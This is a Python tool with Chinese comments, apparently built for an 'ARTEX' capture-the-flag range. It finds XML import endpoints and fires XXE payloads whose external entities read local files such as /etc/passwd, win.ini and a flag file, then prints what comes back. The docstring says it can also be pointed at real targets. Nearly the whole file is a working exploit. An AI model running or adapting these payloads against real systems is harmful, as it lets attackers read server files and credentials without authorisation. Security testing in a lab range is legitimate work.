#!/usr/bin/env python3
"""XXE 端点发现 + 四组对照取证（ARTEX range L5 /api/import 实测可用，也可改 path/key 用于真目标）。

用法:
    # 1) 不知道端点在哪儿：先发现，再取证
    python xxe_probe.py 8890 --discover

    # 2) 已知端点：直接跑四组对照
    python xxe_probe.py 8890 --path /api/import --key xml \
        --secret file:///D:/Artex/tools/range/files/secret/flag.txt

    # 3) 真目标只吃裸 XML
    python xxe_probe.py 8890 --path /api/xml --raw --target file:///etc/passwd

输出:
  --discover : /health 档位 + 候选端点空体 POST 判定 + 请求形状矩阵(raw / JSON 包装 / 错字段名)
  默认       : 四组对照 基线 / 内联实体 / 外部实体 / 业务文件 / 不存在文件，并原样打印 flag+proof

判据见 skill §4.7：
  - 空体 POST 回 200 且带 "parsed" 之类回显字段 = 命中候选（404=无此路/档位不足，401=有门）
  - 形状矩阵里只有一种能回显基线 XML = 必须用那种形状，其它形状空返回是假阴性
  - 外部实体组回显文件正文 => XXE 成立；内联实体不展开属正常（正则实现只认 SYSTEM）
  - 不存在文件组原样返回 = 阴性对照，证明「读到才展开」
"""
import sys, json, argparse, urllib.request, urllib.error

ap = argparse.ArgumentParser()
ap.add_argument("port", nargs="?", type=int, default=8890)
ap.add_argument("--host", default="127.0.0.1")
ap.add_argument("--path", default="/api/import")
ap.add_argument("--key", default="xml", help="JSON 包装时的字段名")
ap.add_argument("--raw", action="store_true", help="发送裸 XML(application/xml) 而不是 JSON 包装")
ap.add_argument("--target", default="file:///C:/Windows/win.ini",
                help="外部实体指向的文件；Linux 用 file:///etc/passwd")
ap.add_argument("--secret", default=None, help="业务文件路径，如 file:///D:/.../files/secret/flag.txt")
ap.add_argument("--discover", action="store_true", help="先做端点发现 + 请求形状矩阵")
ap.add_argument("--candidates", default=None, help="逗号分隔的候选路径，覆盖默认表")
a = ap.parse_args()

BASE = f"http://{a.host}:{a.port}"
opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))  # 回环必须绕代理

CANDIDATES = (a.candidates.split(",") if a.candidates else [
    "/api/import", "/api/xml", "/api/parse", "/api/data/import",
    "/api/upload", "/api/import/xml", "/api/render/template", "/api/template",
])
XML_BASELINE = "<data><item>hello</item></data>"


def http(method, path, data=None, ctype=None):
    headers = {"Content-Type": ctype} if ctype else {}
    req = urllib.request.Request(BASE + path, data=data, method=method, headers=headers)
    try:
        with opener.open(req, timeout=10) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:
        return -1, f"ERR {e!r}"


def send(xml, path=None, key=None, raw=None):
    path = path or a.path
    key = key or a.key
    raw = a.raw if raw is None else raw
    if raw:
        data, ctype = xml.encode("utf-8"), "application/xml"
    else:
        data, ctype = json.dumps({key: xml}).encode("utf-8"), "application/json"
    return http("POST", path, data, ctype)


def brief(body, n=200):
    return body[:n].replace("\n", "\\n")


def discover():
    st, body = http("GET", "/health")
    print(f"== GET /health -> {st} {brief(body, 160)}")
    print("   （level 不够时业务端点回 404：那是档位门，不是端點不存在）")
    st, body = http("GET", "/")
    print(f"== GET /        -> {st} {brief(body, 300)}")
    if "?" in body and not any(ord(c) > 127 for c in body):
        print("   注：hint 里的 '?' 多半是服务端自己写的占位符，别再试 gbk/utf-8 解码。")

    print("\n== 候选端点探测（空体 POST）")
    hits, decoys = [], []
    for p in CANDIDATES:
        st, body = send("", path=p, raw=False)
        mark = ""
        if st == 200 and '"parsed"' in body:
            mark = "  <== 命中?（XML 导入，回显字段 parsed）"
            hits.append(p)
        elif st == 200 and '"rendered"' in body:
            # rendered = 模板求值 / 命令执行，不是 XML 解析面；别在这里试 xxE
            mark = "  （rendered=模板/命令面，不是 XXE）"
            decoys.append(p)
        print(f"  {p:28s} {st}  {brief(body, 120)}{mark}")

    probe_path = hits[0] if hits else a.path
    print(f"\n== 请求形状矩阵 on {probe_path}（假阴性高发区）")
    shapes = [
        ("raw application/xml     ", dict(path=probe_path, raw=True, key=None)),
        (f"json {{\"{a.key}\": ...}}    ", dict(path=probe_path, raw=False, key=a.key)),
        ("json {\"data\": ...}      ", dict(path=probe_path, raw=False, key="data")),
        ("json {\"payload\": ...}   ", dict(path=probe_path, raw=False, key="payload")),
    ]
    chosen = None
    for label, kw in shapes:
        st, body = send(XML_BASELINE, **kw)
        echoed = XML_BASELINE in body
        print(f"  {label} {st} echoed={echoed}  {brief(body, 120)}")
        if echoed and chosen is None:
            chosen = kw
    print("  判据：只有 echoed=True 的那种形状可用；其余空返回是形状错，不是没洞。")
    if chosen:  # 自动把可用形状带进后面的四组对照，省得再手工改 --raw/--key
        a.raw = chosen["raw"]
        if chosen.get("key"):
            a.key = chosen["key"]
        print(f"  >> 自动选用: {'raw-xml' if a.raw else 'json:' + a.key}")
    return probe_path


def controls(path):
    cases = [
        ("A baseline      ", XML_BASELINE),
        ("B internal-entity", '<!DOCTYPE x [<!ENTITY e "INLINE_OK">]><x>&e;</x>'),
        ("C external-file ", f'<!DOCTYPE x [<!ENTITY e SYSTEM "{a.target}">]><x>&e;</x>'),
        ("D missing-file  ", '<!DOCTYPE x [<!ENTITY e SYSTEM "file:///C:/nope_zzz.txt">]><x>&e;</x>'),
    ]
    if a.secret:
        cases.insert(3, ("C2 secret-file  ", f'<!DOCTYPE x [<!ENTITY e SYSTEM "{a.secret}">]><x>&e;</x>'))
    mode = "raw-xml" if a.raw else "json:" + a.key
    print(f"\ntarget = {BASE}{path}  mode={mode}")
    for name, xml in cases:
        st, body = send(xml, path=path)
        print("=" * 24, name, st)
        print(body[:600].replace("\n", "\\n"))
        try:
            d = json.loads(body)
            if isinstance(d, dict) and ("flag" in d or "proof" in d):
                print("  >> FLAG:", d.get("flag"), "| PROOF:", d.get("proof"))
        except Exception:
            pass
    print("\n判据: C 组回显文件正文 => XXE 成立; B 不展开属正常(正则实现只认 SYSTEM); "
          "D 原样返回是阴性对照; 真 flag 看 body.flag(文件里 FLAG{DECOY...} 是诱饵)。")


if __name__ == "__main__":
    p = discover() if a.discover else a.path
    controls(p)
